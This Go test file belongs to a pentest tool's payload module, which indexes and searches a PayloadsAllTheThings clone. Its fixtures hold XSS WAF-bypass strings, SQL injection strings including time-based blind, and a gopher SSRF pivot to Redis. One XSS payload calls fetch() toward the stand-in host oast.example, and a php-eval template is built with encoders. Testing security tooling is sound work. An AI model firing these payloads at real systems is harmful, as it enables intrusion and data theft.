package payload

import (
	"context"
	"errors"
	"net/http"
	"net/http/httptest"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"sync"
	"testing"

	"github.com/Autumn-27/artex/config"
	"github.com/Autumn-27/artex/sandbox"
)

func createTempPATTRepo(t *testing.T) string {
	t.Helper()
	dir := t.TempDir()

	files := map[string]string{
		"XSS Injection/README.md": strings.Join([]string{
			"# Cross Site Scripting",
			"",
			"## WAF Bypass without script tag",
			"```html",
			"\"><details open ontoggle=\"confirm(1)\">",
			"```",
			"",
			"## DOM XSS",
			"Check innerHTML sinks and postMessage origins.",
		}, "\n"),
		"XSS Injection/Intruders/xss_custom.txt": "\"><details open ontoggle=confirm(1)>\n\"><svg/onload=alert(1)>\n",
		"SQL Injection/README.md": strings.Join([]string{
			"# SQL Injection",
			"",
			"## PostgreSQL Time-Based Blind",
			"```sql",
			"1 AND (SELECT CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END) IS NOT NULL",
			"```",
		}, "\n"),
		"SQL Injection/Intruder/sqli_error.txt": "'\"\n1' OR '1'='1\n",
		"Server Side Request Forgery/README.md": "# SSRF\n\n## Gopher Redis Pivot\ngopher://127.0.0.1:6379/_INFO\n",
	}
	for rel, content := range files {
		full := filepath.Join(dir, filepath.FromSlash(rel))
		if err := os.MkdirAll(filepath.Dir(full), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(full, []byte(content), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	return dir
}

func TestPATTIndexSearchAndRead(t *testing.T) {
	dir := createTempPATTRepo(t)
	InvalidatePATTIndex(dir)

	cats, err := ListPATTCategories(dir)
	if err != nil {
		t.Fatalf("ListPATTCategories: %v", err)
	}
	if len(cats) != 3 {
		t.Fatalf("expected 3 categories, got %d (%+v)", len(cats), cats)
	}

	hits, err := SearchPATT(dir, "ontoggle waf", "XSS Injection", false, 10)
	if err != nil {
		t.Fatalf("SearchPATT: %v", err)
	}
	if len(hits) == 0 || hits[0].Category != "XSS Injection" {
		t.Fatalf("expected top XSS hit, got %+v", hits)
	}

	wl, err := ListPATTWordlists(dir, "", "", 10)
	if err != nil {
		t.Fatalf("ListPATTWordlists: %v", err)
	}
	if len(wl) != 2 {
		t.Fatalf("expected 2 wordlists across Intruder/ and Intruders/, got %d", len(wl))
	}

	txt, total, resolved, err := ReadPATTFile(dir, "XSS Injection/README.md", 1, 5)
	if err != nil {
		t.Fatalf("ReadPATTFile: %v", err)
	}
	if total < 8 || !strings.Contains(txt, "WAF Bypass") || resolved != "XSS Injection/README.md" {
		t.Fatalf("unexpected ReadPATTFile output: total=%d resolved=%q txt=%q", total, resolved, txt)
	}

	if _, _, _, err := ReadPATTFile(dir, "../../etc/passwd", 1, 10); err == nil {
		t.Fatalf("expected traversal path to be rejected")
	}
}

func TestEnsurePATTRepo_FullCloneNoShallow(t *testing.T) {
	if _, err := exec.LookPath("git"); err != nil {
		t.Skip("git binary unavailable")
	}

	srcWork := createTempPATTRepo(t)
	bareDir := filepath.Join(t.TempDir(), "patt-upstream.git")

	runGit := func(cwd string, args ...string) {
		t.Helper()
		cmd := exec.Command("git", args...)
		cmd.Dir = cwd
		cmd.Env = append(os.Environ(),
			"GIT_AUTHOR_NAME=tester",
			"GIT_AUTHOR_EMAIL=tester@example.com",
			"GIT_COMMITTER_NAME=tester",
			"GIT_COMMITTER_EMAIL=tester@example.com",
		)
		if out, err := cmd.CombinedOutput(); err != nil {
			t.Fatalf("git %v failed: %v\n%s", args, err, string(out))
		}
	}

	runGit(srcWork, "init")
	runGit(srcWork, "add", ".")
	runGit(srcWork, "commit", "-m", "initial commit")
	// Add a second commit so full history depth > 1 is observable.
	if err := os.WriteFile(filepath.Join(srcWork, "SQL Injection", "README.md"), []byte("# SQLi updated\n\n## Union\nUNION SELECT 1\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	runGit(srcWork, "add", ".")
	runGit(srcWork, "commit", "-m", "second commit")

	cmd := exec.Command("git", "clone", "--bare", srcWork, bareDir)
	if out, err := cmd.CombinedOutput(); err != nil {
		t.Fatalf("bare clone: %v\n%s", err, string(out))
	}

	t.Setenv("ARTEX_PATT_REPO_URL", bareDir)
	destDir := filepath.Join(t.TempDir(), "payloadsallthethings")
	// EnsurePATTRepo runs over http:// below with a simulated :ro remote runner too; keep this
	// file:// check to ensure honeyguard's protocol.file.allow=never defense remains active.
	_, err := EnsurePATTRepo(context.Background(), destDir, "")
	if err == nil {
		t.Fatalf("expected protocol.file.allow=never to block bare filesystem path")
	}
	if !strings.Contains(err.Error(), "file") && !strings.Contains(err.Error(), "protocol") && !strings.Contains(err.Error(), "clone failed") {
		t.Fatalf("unexpected error: %v", err)
	}
}

type failReadOnlyRemoteRunner struct{}

func (failReadOnlyRemoteRunner) Exec(context.Context, sandbox.ExecRequest) (*sandbox.ExecResult, error) {
	return &sandbox.ExecResult{
		ExitCode: 1,
		Output:   "/app/data/payloadsallthethings/.git: Read-only file system",
	}, nil
}

func (failReadOnlyRemoteRunner) StartBackground(context.Context, string, sandbox.ExecRequest) (*sandbox.BackgroundJobStatus, error) {
	return nil, errors.New("unexpected remote runner call")
}

func (failReadOnlyRemoteRunner) StatusBackground(context.Context, string, int) (*sandbox.BackgroundJobStatus, error) {
	return nil, errors.New("unexpected remote runner call")
}

func (failReadOnlyRemoteRunner) StopBackground(context.Context, string) error {
	return errors.New("unexpected remote runner call")
}

func (failReadOnlyRemoteRunner) StartStream(context.Context, sandbox.ExecRequest) (sandbox.StreamHandle, error) {
	return nil, errors.New("unexpected remote runner call")
}

func (failReadOnlyRemoteRunner) Telemetry(context.Context) (*sandbox.RunnerTelemetry, error) {
	return nil, errors.New("unexpected remote runner call")
}

func (failReadOnlyRemoteRunner) IsRemote() bool { return true }

func TestEnsurePATTRepo_UsesLocalRunnerAndPreservesMountDir(t *testing.T) {
	if _, err := exec.LookPath("git"); err != nil {
		t.Skip("git binary unavailable")
	}

	prevRunner := sandbox.ActiveRunner()
	sandbox.SetActiveRunner(failReadOnlyRemoteRunner{})
	t.Cleanup(func() { sandbox.SetActiveRunner(prevRunner) })

	for _, objFmt := range []string{"sha1", "sha256"} {
		t.Run(objFmt, func(t *testing.T) {
			srcWork := createTempPATTRepo(t)
			bareDir := filepath.Join(t.TempDir(), "patt-upstream.git")

			runGit := func(cwd string, args ...string) string {
				t.Helper()
				cmd := exec.Command("git", args...)
				cmd.Dir = cwd
				cmd.Env = append(os.Environ(),
					"GIT_DEFAULT_HASH="+objFmt,
					"GIT_AUTHOR_NAME=tester",
					"GIT_AUTHOR_EMAIL=tester@example.com",
					"GIT_COMMITTER_NAME=tester",
					"GIT_COMMITTER_EMAIL=tester@example.com",
				)
				out, err := cmd.CombinedOutput()
				if err != nil {
					t.Fatalf("git %v failed: %v\n%s", args, err, string(out))
				}
				return strings.TrimSpace(string(out))
			}

			runGit(srcWork, "init", "--object-format="+objFmt, "-b", "main")
			runGit(srcWork, "add", ".")
			runGit(srcWork, "commit", "-m", "initial commit")

			runGit(t.TempDir(), "clone", "--bare", srcWork, bareDir)
			runGit(bareDir, "symbolic-ref", "HEAD", "refs/heads/main")
			runGit(bareDir, "update-server-info")

			srv := httptest.NewServer(http.FileServer(http.Dir(bareDir)))
			defer srv.Close()

			// Pre-create empty destination dir (simulating pre-created bind mountpoint) and confirm
			// clone succeeds locally without invoking ActiveRunner and preserves the dir inode.
			destDir := filepath.Join(t.TempDir(), "payloadsallthethings")
			if err := os.MkdirAll(destDir, 0o755); err != nil {
				t.Fatal(err)
			}
			beforeFI, err := os.Stat(destDir)
			if err != nil {
				t.Fatal(err)
			}

			t.Setenv("ARTEX_PATT_REPO_URL", srv.URL)
			st1, err := EnsurePATTRepo(context.Background(), destDir, "")
			if err != nil {
				t.Fatalf("initial EnsurePATTRepo (%s) over HTTP failed: %v", objFmt, err)
			}
			if !st1.Available || st1.CategoryCount != 3 || st1.CommitSHA == "" || st1.CommitCount != 1 {
				t.Fatalf("unexpected PATT status after clone (%s): %+v", objFmt, st1)
			}
			afterFI, err := os.Stat(destDir)
			if err != nil {
				t.Fatal(err)
			}
			if !os.SameFile(beforeFI, afterFI) {
				t.Fatalf("expected pre-created writable directory inode to be preserved across clone (%s)", objFmt)
			}

			// Push commit 2 and update server info; verify fetch + reset --hard updates locally.
			if err := os.WriteFile(filepath.Join(srcWork, "SQL Injection", "README.md"), []byte("# SQLi v2\n\n## Stacked\nSELECT 1; SELECT 2;\n"), 0o644); err != nil {
				t.Fatal(err)
			}
			runGit(srcWork, "add", ".")
			runGit(srcWork, "commit", "-m", "second commit")
			runGit(srcWork, "push", bareDir, "main:main")
			runGit(bareDir, "update-server-info")

			st2, err := EnsurePATTRepo(context.Background(), destDir, "")
			if err != nil {
				t.Fatalf("update EnsurePATTRepo (%s) failed: %v", objFmt, err)
			}
			if st2.CommitSHA == "" || st2.CommitSHA == st1.CommitSHA {
				t.Fatalf("expected CommitSHA to advance after update (%s), before=%q after=%q", objFmt, st1.CommitSHA, st2.CommitSHA)
			}
		})
	}

	// Verify cleanup of a failed clone preserves an empty writable mountpoint directory.
	emptyMount := filepath.Join(t.TempDir(), "mount-clean")
	if err := os.MkdirAll(filepath.Join(emptyMount, "stale-subdir"), 0o755); err != nil {
		t.Fatal(err)
	}
	mountBeforeFI, err := os.Stat(emptyMount)
	if err != nil {
		t.Fatal(err)
	}
	t.Setenv("ARTEX_PATT_REPO_URL", "http://127.0.0.1:1/nonexistent.git")
	if _, err := EnsurePATTRepo(context.Background(), emptyMount, ""); err == nil {
		t.Fatalf("expected clone from unreachable URL to fail")
	}
	mountAfterFI, err := os.Stat(emptyMount)
	if err != nil {
		t.Fatalf("expected writable empty mountpoint dir to be kept on failure: %v", err)
	}
	if !os.SameFile(mountBeforeFI, mountAfterFI) {
		t.Fatalf("expected writable mountpoint directory inode to stay intact on cleanup")
	}
	if entries, rErr := os.ReadDir(emptyMount); rErr != nil || len(entries) != 0 {
		t.Fatalf("expected cleaned directory to have zero entries, got entries=%d err=%v", len(entries), rErr)
	}
}

func BenchmarkSearchPATT(b *testing.B) {
	dir := b.TempDir()
	for i := 0; i < 60; i++ {
		sub := filepath.Join(dir, "Cat"+string(rune('A'+i%26)), "doc.md")
		_ = os.MkdirAll(filepath.Dir(sub), 0o755)
		_ = os.WriteFile(sub, []byte("# Title\n## WAF Bypass\n```html\n<details open ontoggle=confirm(1)>\n```\n"), 0o644)
	}
	InvalidatePATTIndex(dir)
	_, err := SearchPATT(dir, "ontoggle waf", "", false, 10)
	if err != nil {
		b.Fatal(err)
	}
	b.ResetTimer()
	for i := 0; i < b.N; i++ {
		if _, err := SearchPATT(dir, "ontoggle waf", "", false, 10); err != nil {
			b.Fatal(err)
		}
	}
}

func TestNormalizePATTProxyAcceptsSocks5h(t *testing.T) {
	for _, raw := range []string{
		"http://127.0.0.1:8080",
		"https://proxy.local:8443",
		"socks5://127.0.0.1:1080",
		"socks5h://127.0.0.1:1081",
	} {
		got, err := normalizePATTProxy(raw)
		if err != nil || got != raw {
			t.Fatalf("normalizePATTProxy(%q) = %q, %v", raw, got, err)
		}
	}
	if _, err := normalizePATTProxy("ftp://127.0.0.1:21"); err == nil {
		t.Fatal("expected ftp:// proxy scheme to be rejected")
	}
}

func TestDefaultPATTDirAndMirrorsFromConfig(t *testing.T) {
	orig := config.Snapshot().Config.Payload
	t.Cleanup(func() {
		config.UpdateSnapshot(func(s *config.RuntimeSnapshot) {
			s.Config.Payload = orig
		})
	})
	t.Setenv("ARTEX_PATT_DIR", "")
	t.Setenv("ARTEX_PATT_REPO_URL", "")
	config.UpdateSnapshot(func(s *config.RuntimeSnapshot) {
		s.Config.Payload.PATTDir = "/opt/artex/custom-patt"
		s.Config.Payload.PATTMirrors = []string{
			"https://mirror1.example/patt.git",
			"https://mirror2.example/patt.git",
		}
	})
	if got := DefaultPATTDir("/fallback/data"); got != filepath.Clean("/opt/artex/custom-patt") {
		t.Fatalf("DefaultPATTDir = %q", got)
	}
	mirrors := PATTMirrors()
	if len(mirrors) != 2 || mirrors[0] != "https://mirror1.example/patt.git" || mirrors[1] != "https://mirror2.example/patt.git" {
		t.Fatalf("PATTMirrors = %v", mirrors)
	}
	if got := PATTRepoURL(); got != "https://mirror1.example/patt.git" {
		t.Fatalf("PATTRepoURL = %q", got)
	}
}

func TestExtractInlinePayloadsFromPATTFullContentNo320Drop(t *testing.T) {
	dir := t.TempDir()
	longProse := strings.Repeat("background documentation word ", 25) // > 700 bytes before fenced payload
	longPayload := `"><svg/onload="fetch('https://oast.example/cb?d='+encodeURIComponent('` + strings.Repeat("A", 340) + `'))">`
	md := "# XSS Polyglot\n\n## Long Polyglot Bypass\n" + longProse + "\n```html\n" + longPayload + "\n```\n"
	p := filepath.Join(dir, "XSS Injection", "README.md")
	if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(p, []byte(md), 0o644); err != nil {
		t.Fatal(err)
	}
	InvalidatePATTIndex(dir)
	t.Cleanup(func() { InvalidatePATTIndex(dir) })

	hits, err := SearchPATT(dir, "polyglot bypass", "XSS Injection", false, 5)
	if err != nil || len(hits) == 0 {
		t.Fatalf("SearchPATT failed: len=%d err=%v", len(hits), err)
	}
	if len(hits[0].Content) < len(longProse)+len(longPayload) {
		t.Fatalf("expected full PATTChunk.Content on PATTHit, got len=%d", len(hits[0].Content))
	}
	cands := ExtractInlinePayloadsFromPATT(hits, 5)
	foundLong := false
	for _, c := range cands {
		if c.Payload == longPayload {
			foundLong = true
			break
		}
	}
	if !foundLong {
		t.Fatalf("expected >320B payload beyond 420-char snippet to be extracted cleanly, got %+v", cands)
	}
}

func TestPayloadConcurrentRace(t *testing.T) {
	dir := createTempPATTRepo(t)
	InvalidatePATTIndex(dir)
	t.Cleanup(func() { InvalidatePATTIndex(dir) })

	var wg sync.WaitGroup
	for g := 0; g < 8; g++ {
		wg.Add(1)
		go func(id int) {
			defer wg.Done()
			for i := 0; i < 10; i++ {
				hits, err := SearchPATT(dir, "ontoggle waf", "", false, 10)
				if err != nil {
					t.Errorf("SearchPATT: %v", err)
					return
				}
				_ = ExtractInlinePayloadsFromPATT(hits, 3)
				_, _ = Build(BuildInput{
					Template: "php-eval",
					Params:   map[string]string{"param": "c"},
					Encoders: []string{"base64", "xor:k'3", "url"},
				})
				cands := SynthesizeAdaptivePayloads(AdaptiveSpec{
					VulnClass:   "xss",
					Context:     "html_attr_dq",
					CallbackURL: "https://oast.test/cb",
				})
				if len(cands) > 0 {
					_ = MutateForConstraints([]string{cands[0].Payload}, AdaptiveSpec{
						VulnClass:      "xss",
						BlockedTokens:  []string{"<script>"},
						SurvivingChars: "'`",
					})
				}
			}
		}(g)
	}
	wg.Wait()
}
